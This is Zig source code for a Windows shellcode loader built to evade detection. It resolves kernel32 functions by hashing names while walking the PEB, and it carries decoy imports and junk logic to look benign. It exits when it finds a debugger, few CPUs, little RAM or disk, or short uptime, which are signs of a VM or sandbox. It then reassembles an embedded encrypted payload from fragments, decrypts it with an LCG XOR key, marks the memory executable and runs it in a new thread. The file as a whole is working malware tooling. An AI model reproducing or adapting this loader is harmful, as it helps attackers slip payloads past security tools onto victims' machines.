const std = @import("std");
const builtin = @import("builtin");
const windows = std.os.windows;
const WINAPI = std.builtin.CallingConvention.winapi;

// ===================================================================
// Global Config & Debug helper
// ===================================================================
var enable_debug: bool = true;
var skip_sandbox: bool = false;

fn dbg(comptime fmt: []const u8, args: anytype) void {
    if (enable_debug) {
        std.debug.print("[*] Debug: " ++ fmt ++ "\n", args);
    }
}

// ===================================================================
// Extern Functions (for IAT Decoy & Env Checks)
// ===================================================================
extern "kernel32" fn GetSystemInfo(lpSystemInfo: *SYSTEM_INFO) callconv(WINAPI) void;
extern "kernel32" fn GlobalMemoryStatusEx(lpBuffer: *MEMORYSTATUSEX) callconv(WINAPI) windows.BOOL;
extern "kernel32" fn GetDiskFreeSpaceExW(
    lpDirectoryName: ?windows.LPCWSTR,
    lpFreeBytesAvailableToCaller: ?*u64,
    lpTotalNumberOfBytes: ?*u64,
    lpTotalNumberOfFreeBytes: ?*u64,
) callconv(WINAPI) windows.BOOL;
extern "kernel32" fn GetTickCount64() callconv(WINAPI) u64;

// Decoy - Not used, but present in IAT to mimic a process launcher
extern "kernel32" fn CreateProcessW(
    lpApplicationName: ?windows.LPCWSTR,
    lpCommandLine: ?windows.LPWSTR,
    lpProcessAttributes: ?*anyopaque,
    lpThreadAttributes: ?*anyopaque,
    bInheritHandles: windows.BOOL,
    dwCreationFlags: windows.DWORD,
    lpEnvironment: ?windows.LPVOID,
    lpCurrentDirectory: ?windows.LPCWSTR,
    lpStartupInfo: ?*anyopaque,
    lpProcessInformation: ?*anyopaque,
) callconv(WINAPI) windows.BOOL;

const MEM_COMMIT = 0x1000;
const MEM_RESERVE = 0x2000;
const PAGE_READWRITE = 0x04;
const PAGE_EXECUTE_READ = 0x20;

// ===================================================================
// Windows Structures
// ===================================================================
const SYSTEM_INFO = extern struct {
    wProcessorArchitecture: u16,
    wReserved: u16,
    dwPageSize: u32,
    lpMinimumApplicationAddress: ?*anyopaque,
    lpMaximumApplicationAddress: ?*anyopaque,
    dwActiveProcessorMask: usize,
    dwNumberOfProcessors: u32,
    dwProcessorType: u32,
    dwAllocationGranularity: u32,
    wProcessorLevel: u16,
    wProcessorRevision: u16,
};

const MEMORYSTATUSEX = extern struct {
    dwLength: u32,
    dwMemoryLoad: u32,
    ullTotalPhys: u64,
    ullAvailPhys: u64,
    ullTotalPageFile: u64,
    ullAvailPageFile: u64,
    ullTotalVirtual: u64,
    ullAvailVirtual: u64,
    ullAvailExtendedVirtual: u64,
};

const LIST_ENTRY = extern struct {
    Flink: *LIST_ENTRY,
    Blink: *LIST_ENTRY,
};

const UNICODE_STRING = extern struct {
    Length: u16,
    MaximumLength: u16,
    Buffer: [*:0]const u16,
};

const PEB_LDR_DATA = extern struct {
    Length: u32,
    Initialized: u32,
    SsHandle: ?*anyopaque,
    InLoadOrderModuleList: LIST_ENTRY,
    InMemoryOrderModuleList: LIST_ENTRY,
    InInitializationOrderModuleList: LIST_ENTRY,
};

const LDR_DATA_TABLE_ENTRY = extern struct {
    InLoadOrderLinks: LIST_ENTRY,
    InMemoryOrderLinks: LIST_ENTRY,
    InInitializationOrderLinks: LIST_ENTRY,
    DllBase: ?*anyopaque,
    EntryPoint: ?*anyopaque,
    SizeOfImage: u32,
    FullDllName: UNICODE_STRING,
    BaseDllName: UNICODE_STRING,
    Flags: u32,
};

const PEB = extern struct {
    InheritedAddressSpace: u8,
    ReadImageFileExecOptions: u8,
    BeingDebugged: u8,
    BitField: u8,
    Reserved1: u32,
    Mutant: ?*anyopaque,
    ImageBaseAddress: ?*anyopaque,
    Ldr: *PEB_LDR_DATA,
    ProcessParameters: ?*anyopaque,
};

// ===================================================================
// PE Structures (x64 Precise)
// ===================================================================
const IMAGE_DOS_HEADER = extern struct {
    e_magic: u16,
    e_cblp: u16,
    e_cp: u16,
    e_crlc: u16,
    e_cparhdr: u16,
    e_minalloc: u16,
    e_maxalloc: u16,
    e_ss: u16,
    e_sp: u16,
    e_csum: u16,
    e_ip: u16,
    e_cs: u16,
    e_lfarlc: u16,
    e_ovno: u16,
    e_res: [4]u16,
    e_oemid: u16,
    e_oeminfo: u16,
    e_res2: [10]u16,
    e_lfanew: i32,
};

const IMAGE_DATA_DIRECTORY = extern struct {
    VirtualAddress: u32,
    Size: u32,
};

const IMAGE_FILE_HEADER = extern struct {
    Machine: u16,
    NumberOfSections: u16,
    TimeDateStamp: u32,
    PointerToSymbolTable: u32,
    NumberOfSymbols: u32,
    SizeOfOptionalHeader: u16,
    Characteristics: u16,
};

const IMAGE_OPTIONAL_HEADER64 = extern struct {
    Magic: u16,
    MajorLinkerVersion: u8,
    MinorLinkerVersion: u8,
    SizeOfCode: u32,
    SizeOfInitializedData: u32,
    SizeOfUninitializedData: u32,
    AddressOfEntryPoint: u32,
    BaseOfCode: u32,
    ImageBase: u64,
    SectionAlignment: u32,
    FileAlignment: u32,
    MajorOperatingSystemVersion: u16,
    MinorOperatingSystemVersion: u16,
    MajorImageVersion: u16,
    MinorImageVersion: u16,
    MajorSubsystemVersion: u16,
    MinorSubsystemVersion: u16,
    Win32VersionValue: u32,
    SizeOfImage: u32,
    SizeOfHeaders: u32,
    CheckSum: u32,
    Subsystem: u16,
    DllCharacteristics: u16,
    SizeOfStackReserve: u64,
    SizeOfStackCommit: u64,
    SizeOfHeapReserve: u64,
    SizeOfHeapCommit: u64,
    LoaderFlags: u32,
    NumberOfRvaAndSizes: u32,
    DataDirectory: [16]IMAGE_DATA_DIRECTORY,
};

const IMAGE_NT_HEADERS64 = extern struct {
    Signature: u32,
    FileHeader: IMAGE_FILE_HEADER,
    OptionalHeader: IMAGE_OPTIONAL_HEADER64,
};

const IMAGE_EXPORT_DIRECTORY = extern struct {
    Characteristics: u32,
    TimeDateStamp: u32,
    MajorVersion: u16,
    MinorVersion: u16,
    Name: u32,
    Base: u32,
    NumberOfFunctions: u32,
    NumberOfNames: u32,
    AddressOfFunctions: u32,
    AddressOfNames: u32,
    AddressOfNameOrdinals: u32,
};

const IMAGE_DIRECTORY_ENTRY_EXPORT: u32 = 0;

// ===================================================================
// Hash Functions
// ===================================================================
fn additiveHash(name: []const u8) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |b| {
        h = h +% @as(u32, b);
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

fn additiveHashCI16(name: []const u16) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |ch| {
        const c = if (ch >= 'A' and ch <= 'Z') ch + 32 else ch;
        h = h +% @as(u32, @truncate(c));
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

const H_KERNEL32_DLL: u32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("kernel32.dll"));
const H_VIRTUALALLOC: u32 = additiveHash("VirtualAlloc");
const H_VIRTUALPROTECT: u32 = additiveHash("VirtualProtect");
const H_CREATETHREAD: u32 = additiveHash("CreateThread");
const H_WAITFORSINGLEOBJECT: u32 = additiveHash("WaitForSingleObject");
const H_CLOSEHANDLE: u32 = additiveHash("CloseHandle");
const H_LOADLIBRARYA: u32 = additiveHash("LoadLibraryA");

// ===================================================================
// Get PEB
// ===================================================================
inline fn getPEB() *const PEB {
    return asm volatile ("mov %%gs:0x60, %[peb]"
        : [peb] "=r" (-> *const PEB),
    );
}

// ===================================================================
// API Resolver
// ===================================================================
fn resolveAPI(dll_hash: u32, func_hash: u32) ?*anyopaque {
    const peb = getPEB();
    const ldr = peb.Ldr;

    var current = ldr.InLoadOrderModuleList.Flink;

    while (@intFromPtr(current) != @intFromPtr(&ldr.InLoadOrderModuleList)) : (current = current.Flink) {
        const entry: *LDR_DATA_TABLE_ENTRY = @ptrCast(@alignCast(@as([*]u8, @ptrCast(current)) - @offsetOf(LDR_DATA_TABLE_ENTRY, "InLoadOrderLinks")));

        const dll_name_utf16 = entry.BaseDllName.Buffer[0 .. entry.BaseDllName.Length / 2];

        if (additiveHashCI16(dll_name_utf16) == dll_hash) {
            const dll_base = @intFromPtr(entry.DllBase);

            const dos = @as(*const IMAGE_DOS_HEADER, @ptrFromInt(dll_base));
            const nt = @as(*const IMAGE_NT_HEADERS64, @ptrFromInt(dll_base + @as(usize, @intCast(dos.e_lfanew))));

            const export_dir_rva = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
            if (export_dir_rva == 0) continue;

            const export_dir = @as(*const IMAGE_EXPORT_DIRECTORY, @ptrFromInt(dll_base + export_dir_rva));

            const name_rvas = @as([*]const u32, @ptrFromInt(dll_base + export_dir.AddressOfNames));
            const func_rvas = @as([*]const u32, @ptrFromInt(dll_base + export_dir.AddressOfFunctions));
            const ordinals = @as([*]const u16, @ptrFromInt(dll_base + export_dir.AddressOfNameOrdinals));

            for (0..export_dir.NumberOfNames) |i| {
                const func_name_ptr: [*:0]const u8 = @ptrFromInt(dll_base + name_rvas[i]);
                const func_name = std.mem.span(func_name_ptr);

                if (additiveHash(func_name) == func_hash) {
                    const ordinal = ordinals[i];
                    const func_addr = dll_base + func_rvas[ordinal];
                    return @ptrFromInt(func_addr);
                }
            }
        }
    }
    return null;
}

// ===================================================================
// Type Aliases
// ===================================================================
const VIRTUAL_ALLOC_FN = *const fn (?windows.LPVOID, usize, windows.DWORD, windows.DWORD) callconv(WINAPI) ?windows.LPVOID;
const VIRTUAL_PROTECT_FN = *const fn (windows.LPVOID, usize, windows.DWORD, *windows.DWORD) callconv(WINAPI) windows.BOOL;
const CREATE_THREAD_FN = *const fn (?*anyopaque, usize, *anyopaque, ?*anyopaque, u32, ?*u32) callconv(WINAPI) ?windows.HANDLE;
const WAIT_FOR_SINGLE_OBJECT_FN = *const fn (windows.HANDLE, u32) callconv(WINAPI) u32;
const CLOSE_HANDLE_FN = *const fn (windows.HANDLE) callconv(WINAPI) windows.BOOL;

// ===================================================================
// Environment Check (Anti-VM / Anti-Sandbox)
// ===================================================================
fn checkEnvironment() bool {
    if (skip_sandbox) {
        dbg("Skipping environment checks (--no-sandbox)", .{});
        return true;
    }

    const peb = getPEB();

    // 1. BeingDebugged check
    if (peb.BeingDebugged != 0) {
        dbg("Debugger detected via PEB", .{});
        return false;
    }

    // 2. CPU Count check (< 4)
    var si: SYSTEM_INFO = undefined;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 4) {
        dbg("CPU count {} < 4, potential VM", .{si.dwNumberOfProcessors});
        return false;
    }

    // 3. RAM check (< 4GB)
    var ms: MEMORYSTATUSEX = undefined;
    ms.dwLength = @sizeOf(MEMORYSTATUSEX);
    if (GlobalMemoryStatusEx(&ms) != .FALSE) {
        const total_ram_gb = ms.ullTotalPhys / (1024 * 1024 * 1024);
        if (total_ram_gb < 4) {
            dbg("RAM {} GB < 4, potential VM", .{total_ram_gb});
            return false;
        }
    }

    // 4. Disk check (< 60GB)
    var total_bytes: u64 = 0;
    if (GetDiskFreeSpaceExW(null, null, &total_bytes, null) != .FALSE) {
        const total_disk_gb = total_bytes / (1024 * 1024 * 1024);
        if (total_disk_gb < 60) {
            dbg("Disk {} GB < 60, potential VM", .{total_disk_gb});
            return false;
        }
    }

    // 5. Uptime check (< 30 min)
    const uptime_ms = GetTickCount64();
    const uptime_min = uptime_ms / (1000 * 60);
    if (uptime_min < 30) {
        dbg("Uptime {} min < 30, potential Sandbox", .{uptime_min});
        return false;
    }

    return true;
}

// ===================================================================
// Decoy / Junk Logic
// ===================================================================
noinline fn initAppConfig(allocator: std.mem.Allocator, io: std.Io) bool {
    // Sử dụng allocator để tạo các chuỗi decoy và cấu trúc dữ liệu
    const decoy_key = std.fmt.allocPrint(allocator, "Service_{d}", .{0x1337}) catch return false;
    const decoy_val = std.fmt.allocPrint(allocator, "Active_{s}", .{"v1.0.4"}) catch return false;

    // Thao tác logic giả với các chuỗi
    var sum: usize = 0;
    for (decoy_key) |c| sum += c;
    for (decoy_val) |c| sum += c;

    const content = "status=initialized\nlevel=3";
    const cwd = std.Io.Dir.cwd();
    cwd.writeFile(io, .{ .sub_path = "appcfg.tmp", .data = content }) catch {};

    const result = sum > 0;
    std.mem.doNotOptimizeAway(result);
    return result;
}

fn reassemble(allocator: std.mem.Allocator, obfuscated: []const u8) ![]u8 {
    var fragments = std.mem.splitSequence(u8, obfuscated, " ");
    var shellcode_list = std.ArrayList(u8).empty;
    errdefer shellcode_list.deinit(allocator);

    while (fragments.next()) |frag| {
        if (frag.len == 0) continue;
        var parts = std.mem.splitSequence(u8, frag, "-");
        _ = parts.next(); // junk word
        const idx_str = parts.next() orelse continue;
        const val_str = parts.next() orelse continue;

        const index = try std.fmt.parseInt(usize, idx_str, 10);
        const value = try std.fmt.parseInt(u8, val_str, 10);

        if (index >= shellcode_list.items.len) {
            try shellcode_list.appendNTimes(allocator, 0, index + 1 - shellcode_list.items.len);
        }
        shellcode_list.items[index] = value;
    }
    return try shellcode_list.toOwnedSlice(allocator);
}

// ===================================================================
// Main
// ===================================================================
pub fn main(init: std.process.Init) !void {
    const arena = init.arena.allocator();

    // 0. Parse Arguments for overrides
    const args = init.minimal.args.toSlice(arena) catch &[_][]const u8{};
    for (args[1..]) |arg| {
        if (std.mem.eql(u8, arg, "--no-sandbox")) {
            skip_sandbox = true;
        } else if (std.mem.eql(u8, arg, "--no-debug")) {
            enable_debug = false;
        }
    }

    dbg("Starting loader...", .{});
    dbg("Number of arguments: {}", .{args.len});

    // 1. Run Decoy Logic using Arena (Juicy Main pattern)
    _ = initAppConfig(arena, init.io);

    if (!checkEnvironment()) {
        dbg("Environment check FAILED. Exiting.", .{});
        return;
    }
    dbg("Environment check PASSED.", .{});

    const pVirtualAlloc = resolveAPI(H_KERNEL32_DLL, H_VIRTUALALLOC) orelse {
        dbg("Failed to resolve VirtualAlloc", .{});
        return;
    };
    const pVirtualProtect = resolveAPI(H_KERNEL32_DLL, H_VIRTUALPROTECT) orelse {
        dbg("Failed to resolve VirtualProtect", .{});
        return;
    };
    const pCreateThread = resolveAPI(H_KERNEL32_DLL, H_CREATETHREAD) orelse {
        dbg("Failed to resolve CreateThread", .{});
        return;
    };
    const pWaitForSingleObject = resolveAPI(H_KERNEL32_DLL, H_WAITFORSINGLEOBJECT) orelse {
        dbg("Failed to resolve WaitForSingleObject", .{});
        return;
    };
    const pCloseHandle = resolveAPI(H_KERNEL32_DLL, H_CLOSEHANDLE) orelse {
        dbg("Failed to resolve CloseHandle", .{});
        return;
    };

    dbg("APIs resolved successfully.", .{});

    const va: VIRTUAL_ALLOC_FN = @ptrCast(pVirtualAlloc);
    const vp: VIRTUAL_PROTECT_FN = @ptrCast(pVirtualProtect);
    const ct: CREATE_THREAD_FN = @ptrCast(pCreateThread);
    const wt: WAIT_FOR_SINGLE_OBJECT_FN = @ptrCast(pWaitForSingleObject);
    const cl: CLOSE_HANDLE_FN = @ptrCast(pCloseHandle);

    const LCG_SEED: u32 = 0x1337BEEF;
    const SPLITTED_SHELLCODE = @embedFile("loader_splitted.enc");

    dbg("Reassembling shellcode...", .{});
    const ENCRYPTED_SHELLCODE = try reassemble(arena, SPLITTED_SHELLCODE);
    dbg("Shellcode reassembled, size: {} bytes", .{ENCRYPTED_SHELLCODE.len});

    const page_size: usize = 0x1000;
    const alloc_size = (ENCRYPTED_SHELLCODE.len + page_size - 1) & ~(page_size - 1);
    dbg("Allocation size: 0x{x}", .{alloc_size});

    const addr = va(null, alloc_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE) orelse {
        dbg("VirtualAlloc FAILED", .{});
        return;
    };
    dbg("Memory allocated at: 0x{x}", .{@intFromPtr(addr)});

    const dest = @as([*]u8, @ptrCast(addr))[0..ENCRYPTED_SHELLCODE.len];

    // 4. Giải mã bằng Rolling Key (LCG) trực tiếp vào vùng nhớ đích
    dbg("Decrypting payload...", .{});
    var decrypt_state = LCG_SEED;
    for (ENCRYPTED_SHELLCODE, 0..) |b, i| {
        decrypt_state = decrypt_state *% 1103515245 +% 12345;
        dest[i] = b ^ @as(u8, @truncate(decrypt_state));
    }
    dbg("Payload decrypted.", .{});

    var old_protect: windows.DWORD = 0;
    if (vp(addr, alloc_size, PAGE_EXECUTE_READ, &old_protect) == .FALSE) {
        dbg("VirtualProtect FAILED", .{});
        @memset(dest, 0);
        return;
    }
    dbg("Memory protection set to RX.", .{});

    // Thực thi Shellcode thông qua CreateThread
    dbg("Creating thread for execution...", .{});
    const thread_handle = ct(null, 0, addr, null, 0, null);

    if (thread_handle) |h| {
        dbg("Thread created: 0x{x}", .{@intFromPtr(h)});
        _ = wt(h, 0xFFFFFFFF);
        dbg("Thread finished. Cleaning up...", .{});
        _ = cl(h);
    } else {
        dbg("CreateThread FAILED", .{});
    }

    dbg("Wiping memory and exiting.", .{});
    @memset(dest, 0);
}
